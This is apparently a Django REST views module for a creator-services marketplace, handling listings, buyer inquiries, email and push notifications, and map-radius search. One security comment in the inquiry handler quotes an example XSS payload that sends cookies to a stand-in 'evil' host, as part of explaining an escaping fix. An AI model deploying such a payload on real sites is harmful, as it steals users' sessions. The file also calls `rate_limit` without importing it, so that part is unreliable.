"""
Services marketplace — Fiverr-style productized creator services.

Distinct from gigs_views.py (which models the inverse direction:
brands posting jobs, creators applying). Here the seller is the
creator listing a service, and any authenticated buyer can inquire.

v1 is contact-only — no Stripe / no escrow. The buyer's inquiry
creates a ListingInquiry row and sends an email; the seller and
buyer hash out details off-platform or via DM (existing thread
system in main.py).

Endpoints:
  GET    /api/listings                    public browse (filters)
  POST   /api/listings                    auth — create
  GET    /api/listings/<id>               public detail (increments view_count)
  PATCH  /api/listings/<id>               auth — owner edit
  DELETE /api/listings/<id>               auth — owner delete (cascade inquiries)
  POST   /api/listings/<id>/inquire       auth — buyer sends inquiry
  GET    /api/listings/categories         public — category list (label + slug)
  GET    /api/me/listings                 auth — my listings
  GET    /api/me/inquiries/inbox          auth — inquiries on my listings
  GET    /api/me/inquiries/sent           auth — inquiries I sent

Browse filter knobs (all optional, all combinable):
  ?category=shoutout
  ?q=<text>                 case-insensitive title + description match
  ?price_min=0&price_max=20000  cents — sliders on the UI
  ?lat=25.77&lng=-80.19&radius_km=50  proximity filter for map view
  ?sort=recent|price_asc|price_desc|popular
  ?limit=24&offset=0
"""
import math
from django.db import transaction
from django.db.models import Q, F
from django.shortcuts import get_object_or_404
from rest_framework import status
from rest_framework.decorators import api_view, permission_classes
from rest_framework.permissions import AllowAny, IsAuthenticated
from rest_framework.response import Response

from . import models as M
from .formatters import _time_ago
from .email import send_email
from .security import data_dict
from .push import send_to_user as push_to_user


# ════════════════════════════════════════════════════════════════
# Response shapers
# ════════════════════════════════════════════════════════════════

def _photos(listing: M.Listing) -> list[str]:
    """Split the newline-joined photo_urls into a clean list."""
    raw = listing.photo_urls or ""
    return [u.strip() for u in raw.splitlines() if u.strip()]


def fmt_listing(listing: M.Listing, *, detailed: bool = False) -> dict:
    """Card / detail shape. detailed=True adds full description +
    all photos; the browse grid only needs the first photo + a
    truncated description."""
    seller = listing.seller
    photos = _photos(listing)
    out = {
        "id":             listing.id,
        "title":          listing.title,
        "category":       listing.category,
        "category_label": listing.get_category_display(),
        "price_cents":    listing.price_cents,
        "currency":       listing.currency,
        "delivery_days":  listing.delivery_days,
        "photo":          photos[0] if photos else "",
        "location_label": listing.location_label,
        "location_lat":   listing.location_lat,
        "location_lng":   listing.location_lng,
        "view_count":     listing.view_count,
        "inquiry_count":  listing.inquiry_count,
        "is_active":      listing.is_active,
        "created_at":     _time_ago(listing.created_at),
        "seller": {
            "id":           seller.id,
            "username":     seller.username,
            "display_name": seller.display_name or seller.username,
            "avatar_url":   seller.avatar_url or "",
            "avatar_color": seller.avatar_color or "#FF3CAC",
            "tier":         seller.tier or "Scout",
        },
    }
    if detailed:
        out["description"] = listing.description
        out["photos"] = photos
    else:
        # Truncate description for the card view
        desc = (listing.description or "").strip()
        out["description"] = (desc[:160] + "…") if len(desc) > 160 else desc
    return out


def fmt_inquiry(inq: M.ListingInquiry, *, side: str = "seller") -> dict:
    """side='seller' shows buyer info; side='buyer' shows seller info."""
    other = inq.buyer if side == "seller" else inq.seller
    return {
        "id":           inq.id,
        "listing_id":   inq.listing_id,
        "listing_title": inq.listing.title if inq.listing_id else "",
        "message":      inq.message,
        "contact_hint": inq.contact_hint,
        "status":       inq.status,
        "created_at":   _time_ago(inq.created_at),
        "other": {
            "id":           other.id,
            "username":     other.username,
            "display_name": other.display_name or other.username,
            "avatar_url":   other.avatar_url or "",
            "avatar_color": other.avatar_color or "#FF3CAC",
        },
    }


# ════════════════════════════════════════════════════════════════
# Helpers
# ════════════════════════════════════════════════════════════════

def _maybe_user(request):
    u = getattr(request, "user", None)
    return u if (u and getattr(u, "is_authenticated", False)) else None


def _parse_int(val, *, default=0, lo=None, hi=None):
    try:
        n = int(val)
    except (TypeError, ValueError):
        return default
    if lo is not None and n < lo: return lo
    if hi is not None and n > hi: return hi
    return n


def _parse_float(val, *, default=0.0):
    try:
        return float(val)
    except (TypeError, ValueError):
        return default


def _bounding_box(lat: float, lng: float, radius_km: float):
    """Cheap proximity prefilter — a lat/lng bounding box that
    contains everything within radius_km. We do the SQL filter on
    this box (uses indexes) then refine in Python with the haversine
    distance below. Avoids needing PostGIS for v1."""
    # ~111 km per degree of latitude; cos(lat) for longitude
    dlat = radius_km / 111.0
    dlng = radius_km / max(1.0, 111.0 * abs(math.cos(math.radians(lat))))
    return (lat - dlat, lat + dlat, lng - dlng, lng + dlng)


def _haversine_km(lat1, lng1, lat2, lng2):
    """Great-circle distance in km. Used to refine the bounding-box
    prefilter to true radius filtering."""
    R = 6371.0
    phi1, phi2 = math.radians(lat1), math.radians(lat2)
    dphi = math.radians(lat2 - lat1)
    dlam = math.radians(lng2 - lng1)
    a = math.sin(dphi/2)**2 + math.cos(phi1)*math.cos(phi2)*math.sin(dlam/2)**2
    return 2 * R * math.asin(math.sqrt(a))


# ════════════════════════════════════════════════════════════════
# GET / POST /api/listings
# ════════════════════════════════════════════════════════════════
@api_view(["GET", "POST"])
@permission_classes([AllowAny])
def listings_list_or_create(request):
    if request.method == "GET":
        return _list_listings(request)
    return _create_listing(request)


def _list_listings(request):
    qp = request.query_params
    qs = M.Listing.objects.select_related("seller").filter(is_active=True)

    cat = (qp.get("category") or "").strip().lower()
    if cat:
        qs = qs.filter(category=cat)

    # Cap search-query length to defend against a multi-megabyte `q`
    # that triggers a full table-scan trigram-less ILIKE on the
    # description field — used to be unbounded.
    q = (qp.get("q") or "").strip()[:200]
    if q:
        qs = qs.filter(Q(title__icontains=q) | Q(description__icontains=q))

    price_min = _parse_int(qp.get("price_min"), default=None, lo=0)
    price_max = _parse_int(qp.get("price_max"), default=None, lo=0)
    if price_min is not None:
        qs = qs.filter(price_cents__gte=price_min)
    if price_max is not None:
        qs = qs.filter(price_cents__lte=price_max)

    # Proximity filter — only applied when ALL three params are present.
    lat = qp.get("lat"); lng = qp.get("lng"); radius = qp.get("radius_km")
    proximity = None
    if lat and lng and radius:
        lat_f = _parse_float(lat); lng_f = _parse_float(lng)
        r_km = max(1.0, min(10000.0, _parse_float(radius, default=50.0)))
        lat_lo, lat_hi, lng_lo, lng_hi = _bounding_box(lat_f, lng_f, r_km)
        qs = qs.filter(
            location_lat__gte=lat_lo, location_lat__lte=lat_hi,
            location_lng__gte=lng_lo, location_lng__lte=lng_hi,
        ).exclude(location_lat=0.0, location_lng=0.0)
        proximity = (lat_f, lng_f, r_km)

    sort = (qp.get("sort") or "recent").lower()
    if sort == "price_asc":
        qs = qs.order_by("price_cents", "-created_at")
    elif sort == "price_desc":
        qs = qs.order_by("-price_cents", "-created_at")
    elif sort == "popular":
        qs = qs.order_by("-view_count", "-created_at")
    else:  # recent
        qs = qs.order_by("-created_at")

    limit = _parse_int(qp.get("limit"), default=24, lo=1, hi=100)
    offset = _parse_int(qp.get("offset"), default=0, lo=0)
    rows = list(qs[offset:offset + limit])

    # Refine bounding box → true haversine radius (in Python; small N)
    if proximity is not None:
        lat_c, lng_c, r_km = proximity
        rows = [
            r for r in rows
            if _haversine_km(lat_c, lng_c, r.location_lat, r.location_lng) <= r_km
        ]

    return Response([fmt_listing(r) for r in rows])


def _create_listing(request):
    viewer = _maybe_user(request)
    if not viewer:
        return Response({"detail": "Not authenticated"}, status=status.HTTP_401_UNAUTHORIZED)
    d = data_dict(request)

    title = (d.get("title") or "").strip()
    if not title:
        return Response({"detail": "Title is required"}, status=status.HTTP_400_BAD_REQUEST)
    if len(title) > 120:
        return Response({"detail": "Title too long (max 120 chars)"}, status=status.HTTP_400_BAD_REQUEST)

    description = (d.get("description") or "").strip()
    if len(description) > 4000:
        return Response({"detail": "Description too long (max 4000 chars)"}, status=status.HTTP_400_BAD_REQUEST)

    cat = (d.get("category") or "other").strip().lower()
    valid_cats = {c[0] for c in M.Listing.CATEGORY_CHOICES}
    if cat not in valid_cats:
        cat = "other"

    price_cents = _parse_int(d.get("price_cents"), default=0, lo=0, hi=100_000_000)
    delivery_days = _parse_int(d.get("delivery_days"), default=7, lo=1, hi=365)

    # Photo URLs can come as a list or a newline string
    photos = d.get("photos") or d.get("photo_urls") or ""
    if isinstance(photos, list):
        photos = "\n".join(str(p).strip() for p in photos if p)
    photo_urls = "\n".join(line for line in str(photos).splitlines() if line.strip())[:4000]

    location_label = (d.get("location_label") or "").strip()[:120]
    location_lat = _parse_float(d.get("location_lat"))
    location_lng = _parse_float(d.get("location_lng"))

    listing = M.Listing.objects.create(
        seller=viewer,
        title=title,
        description=description,
        category=cat,
        price_cents=price_cents,
        currency=(d.get("currency") or "USD").strip().upper()[:8] or "USD",
        delivery_days=delivery_days,
        photo_urls=photo_urls,
        location_label=location_label,
        location_lat=location_lat,
        location_lng=location_lng,
        is_active=bool(d.get("is_active", True)),
    )
    return Response(fmt_listing(listing, detailed=True), status=status.HTTP_201_CREATED)


# ════════════════════════════════════════════════════════════════
# GET / PATCH / DELETE /api/listings/<id>
# ════════════════════════════════════════════════════════════════
@api_view(["GET", "PATCH", "DELETE"])
@permission_classes([AllowAny])
def listing_detail(request, listing_id):
    if request.method == "GET":
        return _get_listing(request, listing_id)
    if request.method == "PATCH":
        return _patch_listing(request, listing_id)
    return _delete_listing(request, listing_id)


def _get_listing(request, listing_id):
    listing = M.Listing.objects.select_related("seller").filter(pk=listing_id).first()
    if not listing:
        return Response({"detail": "Listing not found"}, status=status.HTTP_404_NOT_FOUND)
    # Paused listings are still viewable by direct ID (avoid 404
    # on bookmarked links), just hidden from browse.
    M.Listing.objects.filter(pk=listing_id).update(view_count=F("view_count") + 1)
    listing.view_count += 1
    return Response(fmt_listing(listing, detailed=True))


def _patch_listing(request, listing_id):
    viewer = _maybe_user(request)
    if not viewer:
        return Response({"detail": "Not authenticated"}, status=status.HTTP_401_UNAUTHORIZED)
    listing = M.Listing.objects.filter(pk=listing_id, seller=viewer).first()
    if not listing:
        return Response({"detail": "Listing not found"}, status=status.HTTP_404_NOT_FOUND)

    d = data_dict(request)
    # Only the explicitly-set fields move. Keep parity with create
    # validation rules.
    if "title" in d:
        t = (d["title"] or "").strip()
        if not t or len(t) > 120:
            return Response({"detail": "Invalid title"}, status=status.HTTP_400_BAD_REQUEST)
        listing.title = t
    if "description" in d:
        desc = (d["description"] or "").strip()
        if len(desc) > 4000:
            return Response({"detail": "Description too long"}, status=status.HTTP_400_BAD_REQUEST)
        listing.description = desc
    if "category" in d:
        c = (d["category"] or "").strip().lower()
        if c in {x[0] for x in M.Listing.CATEGORY_CHOICES}:
            listing.category = c
    if "price_cents" in d:
        listing.price_cents = _parse_int(d["price_cents"], default=listing.price_cents, lo=0, hi=100_000_000)
    if "delivery_days" in d:
        listing.delivery_days = _parse_int(d["delivery_days"], default=listing.delivery_days, lo=1, hi=365)
    if "photos" in d or "photo_urls" in d:
        photos = d.get("photos") or d.get("photo_urls") or ""
        if isinstance(photos, list):
            photos = "\n".join(str(p).strip() for p in photos if p)
        listing.photo_urls = "\n".join(line for line in str(photos).splitlines() if line.strip())[:4000]
    if "location_label" in d:
        listing.location_label = (d["location_label"] or "").strip()[:120]
    if "location_lat" in d: listing.location_lat = _parse_float(d["location_lat"])
    if "location_lng" in d: listing.location_lng = _parse_float(d["location_lng"])
    if "is_active" in d:    listing.is_active = bool(d["is_active"])

    listing.save()
    return Response(fmt_listing(listing, detailed=True))


def _delete_listing(request, listing_id):
    viewer = _maybe_user(request)
    if not viewer:
        return Response({"detail": "Not authenticated"}, status=status.HTTP_401_UNAUTHORIZED)
    listing = M.Listing.objects.filter(pk=listing_id, seller=viewer).first()
    if not listing:
        return Response({"detail": "Listing not found"}, status=status.HTTP_404_NOT_FOUND)
    listing.delete()  # cascades inquiries
    return Response(status=status.HTTP_204_NO_CONTENT)


# ════════════════════════════════════════════════════════════════
# POST /api/listings/<id>/inquire
# ════════════════════════════════════════════════════════════════
@api_view(["POST"])
@permission_classes([IsAuthenticated])
def listing_inquire(request, listing_id):
    viewer = request.user
    listing = M.Listing.objects.select_related("seller").filter(pk=listing_id).first()
    if not listing or not listing.is_active:
        return Response({"detail": "Listing not found"}, status=status.HTTP_404_NOT_FOUND)
    if listing.seller_id == viewer.id:
        return Response({"detail": "You can't inquire on your own listing"},
                        status=status.HTTP_400_BAD_REQUEST)

    d = data_dict(request)
    message = (d.get("message") or "").strip()
    if not message:
        return Response({"detail": "Message is required"}, status=status.HTTP_400_BAD_REQUEST)
    if len(message) > 2000:
        return Response({"detail": "Message too long (max 2000 chars)"}, status=status.HTTP_400_BAD_REQUEST)
    contact_hint = (d.get("contact_hint") or "").strip()[:160]

    # Inquiry abuse / email-spam defense — 30 inquiries per user
    # per day. Without this, a single signed-in attacker could spam
    # every seller's notification inbox at thousands of emails/min.
    rate_limit("inquire", str(viewer.id), max_hits=30, window_s=86400)

    with transaction.atomic():
        inq = M.ListingInquiry.objects.create(
            listing=listing,
            buyer=viewer,
            seller=listing.seller,
            message=message,
            contact_hint=contact_hint,
        )
        M.Listing.objects.filter(pk=listing_id).update(inquiry_count=F("inquiry_count") + 1)

    # Email best-effort — don't fail the API if SMTP / Resend is down.
    # We don't have seller.notify_email yet, so we send to their account
    # email if it looks like a real address. (Some legacy users have
    # usernames in the email column; just try it and let send_email
    # gracefully no-op on garbage.)
    try:
        seller_email = (listing.seller.email or "").strip()
        if seller_email and "@" in seller_email:
            # HTML-escape every user-controlled field. Was f-string
            # interpolating buyer_name + message + listing.title +
            # contact_hint directly into HTML — a buyer with a
            # display_name of `<script>fetch('//evil/?'+cookie)</script>`
            # could pop script in the seller's webmail preview.
            from html import escape as _esc
            buyer_name = viewer.display_name or viewer.username or "A buyer"
            send_email(
                to=seller_email,
                subject=f"New inquiry on \"{listing.title}\" — Synfluencers",
                html_body=(
                    f"<p><strong>{_esc(buyer_name)}</strong> just sent you an inquiry "
                    f"about your service <em>{_esc(listing.title)}</em>.</p>"
                    f"<blockquote style='border-left:3px solid #ff0033;padding-left:12px;color:#444'>"
                    f"{_esc(message)}</blockquote>"
                    + (f"<p>Preferred contact: <code>{_esc(contact_hint)}</code></p>" if contact_hint else "")
                    + "<p>Reply directly through Synfluencers or via the contact "
                    "method they shared.</p>"
                ),
                text_body=(
                    f"{buyer_name} sent you an inquiry about \"{listing.title}\":\n\n"
                    f"{message}\n\n"
                    + (f"Preferred contact: {contact_hint}\n\n" if contact_hint else "")
                    + "Reply through Synfluencers or via the contact they shared."
                ),
            )
    except Exception:
        pass  # email failure must never block the inquiry

    # Push notification — same best-effort posture as the email.
    # send_to_user is a logged no-op until APNs / FCM credentials
    # land in env, so this is always safe to call.
    try:
        buyer_name = viewer.display_name or viewer.username or "Someone"
        push_to_user(
            listing.seller,
            title=f"New inquiry on \"{listing.title[:50]}\"",
            body=f"{buyer_name}: {message[:140]}",
            data={
                "type":       "inquiry",
                "listing_id": str(listing.id),
                "inquiry_id": str(inq.id),
            },
            category="LISTING_INQUIRY",
        )
    except Exception:
        pass

    return Response(fmt_inquiry(inq, side="buyer"), status=status.HTTP_201_CREATED)


# ════════════════════════════════════════════════════════════════
# GET /api/listings/categories
# ════════════════════════════════════════════════════════════════
@api_view(["GET"])
@permission_classes([AllowAny])
def listing_categories(request):
    """Returns the category enum so the FE doesn't have to hard-code
    a duplicate copy. Each entry is {slug, label}."""
    return Response([
        {"slug": slug, "label": label}
        for slug, label in M.Listing.CATEGORY_CHOICES
    ])


# ════════════════════════════════════════════════════════════════
# GET /api/me/listings
# ════════════════════════════════════════════════════════════════
@api_view(["GET"])
@permission_classes([IsAuthenticated])
def my_listings(request):
    """All my listings, including paused ones (which browse hides)."""
    viewer = request.user
    qs = (
        M.Listing.objects
        .select_related("seller")
        .filter(seller=viewer)
        .order_by("-created_at")
    )
    return Response([fmt_listing(r, detailed=True) for r in qs])


# ════════════════════════════════════════════════════════════════
# GET /api/me/inquiries/inbox  (seller view)
# GET /api/me/inquiries/sent   (buyer  view)
# ════════════════════════════════════════════════════════════════
@api_view(["GET"])
@permission_classes([IsAuthenticated])
def my_inquiries_inbox(request):
    qs = (
        M.ListingInquiry.objects
        .select_related("listing", "buyer", "seller")
        .filter(seller=request.user)
        .order_by("-created_at")
    )
    return Response([fmt_inquiry(i, side="seller") for i in qs])


@api_view(["GET"])
@permission_classes([IsAuthenticated])
def my_inquiries_sent(request):
    qs = (
        M.ListingInquiry.objects
        .select_related("listing", "buyer", "seller")
        .filter(buyer=request.user)
        .order_by("-created_at")
    )
    return Response([fmt_inquiry(i, side="buyer") for i in qs])
